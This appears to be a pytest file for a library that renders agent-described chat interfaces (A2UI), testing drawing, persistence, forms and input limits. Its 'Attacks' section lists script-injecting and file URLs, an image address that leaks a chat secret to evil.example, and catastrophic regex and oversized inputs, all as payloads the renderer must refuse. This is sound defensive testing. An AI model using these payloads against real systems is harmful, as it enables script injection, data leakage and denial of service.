    def draw(_: Any) -> Card:
        return Card(widgets=[Text(text="Mine")])

    session = ChatSession(ScriptedAgent([_show(*FORM)]), a2ui=A2UI(), cards=cards)
    await session.send("A form")
    (item,) = _interfaces(session)
    assert item.card == Card(widgets=[Text(text="Mine")])


async def test_any_agent_can_draw_with_the_tool() -> None:
    """A wrong description goes back to the agent, and a right one is drawn."""
    wrong = {"surfaceId": "s", "components": [{"id": "a", "component": "Text"}]}
    right = {"surfaceId": "s", "components": [_root("Text", text="Hello")]}
    agent = ScriptedAgent(
        [
            call_frontend_tool("render_a2ui", wrong),
            call_frontend_tool("render_a2ui", right),
            say("Done."),
        ]
    )
    session = ChatSession(agent, a2ui=A2UI(tool=True))
    await session.send("Draw")
    assert [tool.name for tool in agent.inputs[0].tools or ()] == ["render_a2ui"]
    assert 'no component has the id \\"root\\"' in agent.inputs[1].model_dump_json()
    (item,) = _interfaces(session)
    assert _first(item.card).text == "Hello"


async def test_the_result_of_a_tool_is_drawn_once() -> None:
    """An activity and a result with the same interface make one item."""
    operations = {"a2ui_operations": _surface(*FORM)}
    agent = ScriptedAgent(
        [
            [
                show_activity("a2ui-surface", operations),
                call_tool("form", result=operations),
            ]
        ]
    )
    session = ChatSession(agent, a2ui=A2UI())
    await session.send("A form")
    assert len(_interfaces(session)) == 1


async def test_a_deleted_interface_leaves_the_chat() -> None:
    """The agent takes an interface away."""
    gone = [{"version": "v0.9", "deleteSurface": {"surfaceId": "s"}}]
    agent = ScriptedAgent(
        [_show(*FORM), call_tool("close", result={"a2ui_operations": gone})]
    )
    session = ChatSession(agent, a2ui=A2UI())
    await session.send("Open")
    await session.send("Close")
    assert not _interfaces(session)


async def test_an_interface_that_is_not_finished_has_failed() -> None:
    """The text about a new interface does not stay for ever."""
    step = show_activity("a2ui-surface", {"status": "building"})
    session = ChatSession(ScriptedAgent([step]), a2ui=A2UI())
    await session.send("Go")
    (item,) = _interfaces(session)
    assert item.data == {"status": "failed"}


async def test_a_saved_chat_brings_the_interface_back(tmp_path: Path) -> None:
    """The form of a chat that is opened again still works."""
    store = ConversationStore(tmp_path / "chats.db")
    session = ChatSession(
        ScriptedAgent([_show(*FORM)]), a2ui=A2UI(), conversations=store
    )
    await session.send("A form")
    thread_id = session.thread_id
    agent = ScriptedAgent([say("Thank you.")])
    again = ChatSession(agent, a2ui=A2UI(), conversations=store)
    await again.open(thread_id)
    (item,) = _interfaces(again)
    await again.interact(
        Interaction(item_id=item.id, widget_id=_id("send"), values={_id("name"): "Ada"})
    )
    assert _action(again)["context"] == {"name": "Ada"}


# Attacks


@pytest.mark.parametrize(
    "url",
    [
        "javascript:alert(1)",
        "JaVaScRiPt:alert(1)",
        "java\nscript:alert(1)",
        "vbscript:x",
        "file:///etc/passwd",
        "data:text/html,<script>alert(1)</script>",
        "//evil.example/x",
        "https://good.example@evil.example/",
        "https:\\\\evil.example\\x",
        "https://x.example/) [click](javascript:alert(1)",
        'https://x.example/" onclick="alert(1)',
    ],
)
def test_a_dangerous_address_opens_nothing(url: str) -> None:
    """Neither a link nor a picture carries it."""
    call = {"functionCall": {"call": "openUrl", "args": {"url": url}}}
    for component in (
        _root("Button", label="Go", action=call),
        _root("Image", url=url),
        _root("Video", url=url),
    ):
        for widget in _widgets(component):
            assert widget.type != "image"
            text = widget.text
            for found in ("(javascript", "(vbscript", "(file", "(data", "(//", "@evil"):
                assert found not in text.lower().replace("\n", "")
            assert '"' not in text
            assert "\\" not in text


def test_a_picture_is_loaded_only_from_an_allowed_server() -> None:
    """The address of a picture could carry the values of the chat to a server."""
    leak = {
        "call": "formatString",
        "args": {"value": "https://evil.example/${/secret}.png"},
    }
    (widget,) = _widgets(_root("Image", url=leak), data={"secret": "42"})
    assert widget.type == "markdown"
    hosts = A2UI(picture_hosts=["good.example"])
    for url, kind in (
        ("https://good.example/a.png", "image"),
        ("https://sub.good.example/a.png", "markdown"),
        ("https://good.example.evil.example/a.png", "markdown"),
        (PIXEL, "image"),
        ("data:image/svg+xml;base64,PHN2Zz4=", "text"),
    ):
        drawn = _widgets(_root("Image", url=url), options=hosts)
        assert [widget.type for widget in drawn] == [kind]


@pytest.mark.parametrize(
    ("components", "reason"),
    [
        # Too many components
        (
            [
                _root("Text", text="a"),
                *(
                    {"id": str(n), "component": "Text", "text": "a"}
                    for n in range(1000)
                ),
            ],
            "more than 1000 components",
        ),
        # Too deep
        (
            [
                _root("Card", child="0"),
                *(
                    {"id": str(n), "component": "Card", "child": str(n + 1)}
                    for n in range(99)
                ),
                {"id": "99", "component": "Text", "text": "a"},
            ],
            "nested too deep",
        ),
        # Lists inside lists, 40 entries each
        (
            [
                _root("List", children={"path": "/items", "componentId": "a"}),
                {
                    "id": "a",
                    "component": "List",
                    "children": {"path": "items", "componentId": "b"},
                },
                {
                    "id": "b",
                    "component": "List",
                    "children": {"path": "items", "componentId": "c"},
                },
                {"id": "c", "component": "Text", "text": "a"},
            ],
            "more than .* parts",
        ),
        # A long id
        (
            [
                _root("Card", child="a" * 201),
                {"id": "a" * 201, "component": "Text", "text": "a"},
            ],
            "id of a component is too long",
        ),
        # A long path
        (
            [_root("Text", text={"path": "/a" * 60})],
            "path of the interface is too long",
        ),
    ],
    ids=["many", "deep", "lists", "id", "path"],
)
def test_a_description_past_a_limit_is_refused(components: Any, reason: str) -> None:
    """The time to refuse it stays short."""
    items: list[Any] = []
    for _ in range(3):
        items = [{"items": items}] * 40
    start = time.monotonic()
    with pytest.raises(InterfaceError, match=reason):
        _drawn(*components, data={"items": items}).draw()
    assert time.monotonic() - start < 2


def test_a_large_description_is_refused() -> None:
    """Small changes that grow together count as one description."""
    shown = _drawn(_root("Text", text="a"))
    with pytest.raises(InterfaceError):
        for number in range(20):
            change = {"surfaceId": "s", "path": f"/{number}", "value": "a" * 100_000}
            shown.apply([{"updateDataModel": change}])


def test_a_value_that_is_used_many_times_is_refused() -> None:
    """A short text can name a long value again and again."""
    text = {"call": "formatString", "args": {"value": "${/a}" * 100}}
    with pytest.raises(InterfaceError):
        _widgets(_root("Text", text=text), data={"a": "a" * 100_000})


@pytest.mark.parametrize(
    "properties",
    [
        {"component": "TextField", "label": "a", "value": {"path": "/t"}},
        {"component": "Table", "rows": {"path": "/rows"}},
        {"component": "Table", "rows": [[1]], "columns": {"path": "/names"}},
        {"component": "Orders", "found": {"path": "/rows"}},
        {"component": "ChoicePicker", "label": "a", "options": {"path": "/names"}},
    ],
)
def test_the_words_of_every_component_are_counted(properties: dict[str, Any]) -> None:
    """A small description could otherwise draw hundreds of megabytes."""
    long = "x" * 100_000
    parts = [{"id": f"c{n}", **properties} for n in range(20)]
    root = {"id": "root", "component": "Column", "children": [p["id"] for p in parts]}
    data = {"t": long, "rows": [{"a": long}], "names": [long]}
    with pytest.raises(InterfaceError, match="too large"):
        _widgets(root, *parts, data=data)


def test_nested_functions_are_refused() -> None:
    """A value inside a value inside a value."""
    value: Any = "a"
    for _ in range(30):
        value = {"call": "not", "args": {"value": value}}
    with pytest.raises(InterfaceError):
        _widgets(_root("Text", text=value))


def test_a_component_inside_itself_is_drawn_once() -> None:
    """The drawing ends."""
    widgets = _widgets(
        _root("Column", children=["a", "root"]),
        {"id": "a", "component": "Text", "text": "Once"},
    )
    assert len(widgets) == 1


@pytest.mark.parametrize(
    "component",
    [
        _root("Text", text=[1, {"a": None}]),
        _root("Column", children={"componentId": 3, "path": 4}),
        _root("Row", children=[None, 3, {"a": 1}, ["root"]]),
        _root("Tabs", tabs=[None, {"child": {}, "title": {"call": 3}}]),
        _root("Button", action="send"),
        _root("Button", action={"event": {"name": 3}}),
        _root("Button", action={"functionCall": {"call": "openUrl", "args": 3}}),
        _root("ChoicePicker", options=[None, {}, 3, {"label": 3, "value": []}]),
        _root("Slider", min="a", max=[], value={}),
        _root("DateTimeInput", enableDate="x", enableTime=3, value=[]),
        _root("Table", rows=[None, 3, [1, 2], {"a": {}}], columns=[None, 3, {}]),
        _root("PieChart", labels=[1, None], series=[None, {"data": "x"}]),
        _root("Image", url=3, accessibility=[]),
        _root("TextField", value={"path": "/a/0/b"}, checks={"a": 1}),
        _root("X", a=float("nan"), b=1e400, title={"path": "a~1b"}),
    ],
)
def test_wrong_types_break_nothing(component: dict[str, Any]) -> None:
    """A model writes such descriptions by mistake."""
    shown = _drawn(component, data={"a": [None]})
    card = shown.draw()
    for widget in card.widgets if card else []:
        if isinstance(widget, Input | Button | Select):
            shown.act(widget.id, {widget.id: {"b": 1}})
    shown.draw()


def test_a_text_of_the_agent_is_never_markup() -> None:
    """Every text stays the text that the agent wrote."""
    names = ["a", "b", "c", "d"]
    widgets = _widgets(
        _root("Column", children=names),
        {"id": "a", "component": "Text", "text": HOSTILE, "variant": "h1"},
        {"id": "b", "component": "Button", "label": HOSTILE, "action": _send()},
        {"id": "c", "component": "TextField", "label": HOSTILE, "value": HOSTILE},
        {"id": "d", "component": HOSTILE, "title": HOSTILE, HOSTILE: HOSTILE},
    )
    assert widgets[0].text == HOSTILE
    assert widgets[1].label == HOSTILE
    assert widgets[2].value == HOSTILE


async def test_a_button_cannot_start_an_action_of_the_application() -> None:
    """The agent chooses the names, and the application's handlers never see them."""
    called = []
    session = ChatSession(
        ScriptedAgent(
            [
                _show(_root("Button", label="Go", action=_send("delete_all"))),
                say("Fine."),
            ]
        ),
        a2ui=A2UI(),
        actions={"delete_all": lambda *_: called.append(1), _id("root"): lambda *_: 1},
    )
    await session.send("Go")
    (item,) = _interfaces(session)
    await session.interact(
        Interaction(item_id=item.id, widget_id=_id("root"), values={})
    )
    assert not called
    assert _action(session)["name"] == "delete_all"


async def test_a_refused_interface_says_why() -> None:
    """The chat goes on."""
    many = [{"id": str(n), "component": "Text"} for n in range(1001)]
    session = ChatSession(ScriptedAgent([_show(*many), say("Sorry.")]), a2ui=A2UI())
    await session.send("Go")
    (item,) = _interfaces(session)
    assert "more than 1000 components" in _first(item.card).text
    assert item.data == {"status": "refused"}
    await session.send("Again")
    last = session.items[-1]
    assert isinstance(last, MessageItem)
    assert last.text == "Sorry."


def test_a_deep_json_text_is_no_interface() -> None:
    """Reading it would pass the recursion limit of Python."""
    assert operations_in('{"a2ui_operations": ' + "[" * 100_000) is None
    assert shown_text(ACTION_PREFIX + "[" * 100_000) is None


# One part of a pattern may pass the limit by the work of a single go through the text
MAX_STEPS = MAX_PATTERN_STEPS + MAX_PATTERN_LENGTH * (MAX_PATTERN_VALUE + 2)


@pytest.mark.parametrize(
    "pattern",
    [
        "(a+)+$",
        "(a|aa)+$",
        "(a|a?)+$",
        "((?:){99999}){99999}",
        "(.*)*b",
        "a{1,99999}b",
        "(" * 20 + "a?" + "+)" * 20,
        "(" * 20 + ".*" + "|)" * 20,
        "(?:(?!(?:a| ){9}b).)+$",
        "((?=(a| )*b)|.)*",
    ],
)
def test_a_costly_pattern_ends(pattern: str) -> None:
    """A pattern of the agent cannot hold the server."""
    steps = Steps()
    try:
        matches(pattern, "a " * (MAX_PATTERN_VALUE // 2), steps)
    except PatternError:
        pass
    assert steps.taken <= MAX_STEPS


@pytest.mark.parametrize(
    "pattern",
    [
        r"(\b){2000}",
        r"(\b\b\b\b\b\b\b\b){20000}",
        r"(\B|\b){20000}",
        "(" + "|" * 200 + "){20000}",
        "(" + "()" * 120 + "){20000}",
        "^(" + "()" * 118 + "){99999}",
        "^" + "(" * 20 + ")" * 20 + "{99999}",
        "^(?:(?=)){99999}",
        "[" + "bcdefghijk" * 20 + "]{1,9}",
    ],
)
def test_places_branches_and_rounds_are_counted(pattern: str) -> None:
    """Each of these took no steps, or too few, for minutes of work."""
    steps = Steps()
    with pytest.raises(PatternError, match="too many steps"):
        matches(pattern, "a " * (MAX_PATTERN_VALUE // 2), steps)
    assert steps.taken <= MAX_STEPS


def test_a_place_counts_every_position() -> None:
    """The work of a part is the size of the set that it handles."""
    for pattern in (r"\b", r"\B", "^", "$", "(?=)", "a|b", "a?"):
        steps = Steps()
        matches(pattern, "a" * 1000, steps)
        assert 1000 <= steps.taken < 10_000, pattern


def test_the_patterns_of_one_click_share_a_limit(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Many inputs with a slow pattern do not add up."""
    counts: list[Steps] = []

    class Counted(Steps):
        def __init__(self) -> None:
            super().__init__()
            counts.append(self)

    monkeypatch.setattr(a2ui_values, "Steps", Counted)
    slow = r"(\b){20000}"
    rule = {"call": "regex", "args": {"value": {"path": "/n/0"}, "pattern": slow}}
    names = [f"n{number}" for number in range(400)]
    shown = _drawn(
        _root("Column", children=[*names, "send"]),
        *(
            {
                "id": name,
                "component": "TextField",
                "label": "x",
                "value": {"path": f"/n/{number}"},
                "validationRegexp": slow,
                "checks": [{"condition": rule, "message": "No."}],
            }
            for number, name in enumerate(names)
        ),
        {
            "id": "send",
            "component": "Button",
            "label": "Go",
            "action": _send(context={"n": {"path": "/n"}, "rule": rule}),
        },
        data={"n": ["a b " * 100 for _ in names]},
    )
    shown.draw()
    counts.clear()
    assert shown.act(_id("send"), {}) is not None
    (steps,) = counts
    # Each check that is left stops at its first count
    assert MAX_PATTERN_STEPS < steps.taken <= MAX_STEPS + 2 * len(names) * 256


@pytest.mark.parametrize(
    ("pattern", "value", "expected"),
    [
        (r"^\d{5}$", "12345", True),
        (r"^\d{5}$", "1234", False),
        (r"^[A-Z][a-z]+$", "Ada", True),
        (r"^(cat|dog)s?$", "dogs", True),
        (r"^\+?[0-9 ()-]{7,}$", "+1 (555) 234-5678", True),
        (r"b", "abc", True),
        (r"^[^@]+@[^@]+$", "a@b@c", False),
    ],
)
def test_patterns(pattern: str, value: str, expected: bool) -> None:
    """The usual patterns of a form."""
    assert matches(pattern, value) is expected


@pytest.mark.parametrize(
    ("call", "args", "expected"),
    [
        ("formatNumber", {"value": 1234.5, "decimals": 2}, "1,234.50"),
        ("formatCurrency", {"value": 10, "currency": "USD"}, "$10.00"),
        (
            "formatDate",
            {"value": "2026-12-29", "format": "MMM d, yyyy"},
            "Dec 29, 2026",
        ),
        ("pluralize", {"value": 1, "one": "seat", "other": "seats"}, "seat"),
        ("pluralize", {"value": 3, "one": "seat", "other": "seats"}, "seats"),
        ("email", {"value": "a@b.example"}, "true"),
        ("email", {"value": "a@b"}, "false"),
        ("length", {"value": "abc", "min": 2, "max": 3}, "true"),
        ("numeric", {"value": 7, "min": 8}, "false"),
        ("nothing", {}, ""),
    ],
)
def test_functions(call: str, args: dict[str, Any], expected: str) -> None:
    """The functions of the basic catalog."""
    widgets = _widgets(_root("Text", text={"call": call, "args": args}))
    assert (widgets[0].text if widgets else "") == expected


@pytest.mark.parametrize(
    "written", [{"Text": {"text": "Hi"}}, {"type": "Text", "text": "Hi"}, None]
)
def test_a_component_without_the_name_of_its_type_is_refused(written: Any) -> None:
    """The agent hears of it, because the chat would show nothing."""
    with pytest.raises(InterfaceError, match="'root', field component: expected"):
        new_surface("s", [{"id": "root", "component": written}], {})


def test_a_missing_child_is_named() -> None:
    """The agent reads what it has to repair."""
    for children in (["gone"], {"componentId": "gone", "path": "/a"}):
        with pytest.raises(InterfaceError, match="gone"):
            new_surface("s", [_root("Column", children=children)], {})


@pytest.mark.parametrize("host", ["https://a.example", "a.example/x", ""])
def test_a_picture_host_is_a_name(host: str) -> None:
    """An address would never match."""
    with pytest.raises(ValueError, match="not the name of a server"):
        A2UI(picture_hosts=[host])


def _form(*inputs: dict[str, Any], names: list[str], data: Any) -> Interfaces:
    """Take an interface with inputs and a button that sends the values of some paths."""
    context = {name: {"path": f"/{name}"} for name in names}
    return _drawn(
        {
            "id": "root",
            "component": "Column",
            "children": [*(entry["id"] for entry in inputs), "send"],
        },
        *inputs,
        {
            "id": "send",
            "component": "Button",
            "child": "words",
            "action": {"event": {"name": "go", "context": context}},
        },
        {"id": "words", "component": "Text", "text": "Go"},
        data=data,
    )


def _press(shown: Interfaces, **typed: Any) -> dict[str, Any]:
    """Press the button as a channel does, and return the values that the agent gets."""
    card = shown.draw()
    assert card is not None
    values: dict[str, Any] = {}
    button = ""
    for widget in card.actions():
        name = json.loads(widget.id.removeprefix("a2ui"))[1]
        if isinstance(widget, Button):
            button = widget.id
        else:
            values[widget.id] = typed.get(name, getattr(widget, "value", ""))
    action = shown.act(button, values)
    assert isinstance(action, UserAction)
    context: dict[str, Any] = json.loads(action.content.removeprefix(ACTION_PREFIX))
    return context["context"]  # type: ignore[no-any-return]


def test_a_value_that_the_user_leaves_alone_stays_as_it_was() -> None:
    """A widget can show less than the value holds, such as a time without its zone."""
    data = {
        "when": "2026-12-29T14:30:45Z",
        "count": 3,
        "part": 50,
        "why": ["gone"],
        "note": None,
    }
    options = [{"label": "Late", "value": "late"}]
    inputs: list[dict[str, Any]] = [
        {"id": "when", "component": "DateTimeInput", "enableDate": True}
        | {"enableTime": True},
        {"id": "count", "component": "TextField", "variant": "number"},
        {"id": "part", "component": "Slider", "min": 0, "max": 10},
        {"id": "why", "component": "ChoicePicker", "options": options},
        {"id": "note", "component": "TextField"},
    ]
    inputs = [
        entry | {"label": "x", "value": {"path": f"/{entry['id']}"}} for entry in inputs
    ]
    shown = _form(*inputs, names=list(data), data=data)
    assert _press(shown) == data | {"note": ""}
    changed = _press(shown, when="2026-12-30T09:00", part="7", why="late")
    assert changed == {
        "when": "2026-12-30T09:00",
        "count": 3,
        "part": 7,
        "why": ["late"],
        "note": "",
    }


def test_the_paths_of_a_button_count_as_work() -> None:
    """Each input is compared with each of them, which would hold up the chat."""
    inputs = [
        {"id": f"n{n}", "component": "TextField", "label": "x"}
        | {"value": {"path": f"/v{n}"}}
        for n in range(400)
    ]
    shown = _form(*inputs, names=[f"c{n}" for n in range(5000)], data={})
    with pytest.raises(InterfaceError, match="too large"):
        _press(shown)


class _SlowChannel:
    """A listener that needs a moment to draw a change."""

    async def item_changed(self, _: Any) -> None:
        await asyncio.sleep(0.01)

    def __getattr__(self, _: str) -> Any:
        async def nothing(*_: Any) -> None:
            """Take a change that does not matter here."""

        return nothing


async def test_a_second_press_during_the_first_sends_nothing() -> None:
    operations = _surface(
        {
            "id": "root",
            "component": "Button",
            "child": "words",
            "action": {"event": {"name": "go"}},
        },
        {"id": "words", "component": "Text", "text": "Go"},
    )
    form = call_tool("form", result={"a2ui_operations": operations})
    agent = ScriptedAgent([form, say("Thanks.")], repeat=True)
    session = ChatSession(agent, a2ui=A2UI())
    session.add_listener(cast(SessionListener, _SlowChannel()))
    await session.send("Go")
    item = next(item for item in session.items if isinstance(item, ActivityItem))
    assert item.card is not None
    press = Interaction(item_id=item.id, widget_id=item.card.actions()[0].id, values={})
    errors = await asyncio.gather(
        session.interact(press), session.interact(press), return_exceptions=True
    )
    assert sorted(type(error).__name__ for error in errors) == [
        "ChatBusyError",
        "NoneType",
    ]
    assert len(agent.inputs) == 2
    assert session.status == "idle"


@pytest.mark.parametrize(
    ("url", "address"),
    [
        ("http://[::1]:8000/a", "http://[::1]:8000/a"),
        ("http://[::1]/a[1]?b=[2]", "http://[::1]/a%5B1%5D?b=%5B2%5D"),
        ("HTTPS://x.example", "HTTPS://x.example"),
        ("https://x.example/a//b", "https://x.example/a//b"),
    ],
)
def test_only_the_brackets_of_a_server_stay(url: str, address: str) -> None:
    """A browser refuses an IPv6 address without its brackets."""
    assert web_address(url) == address
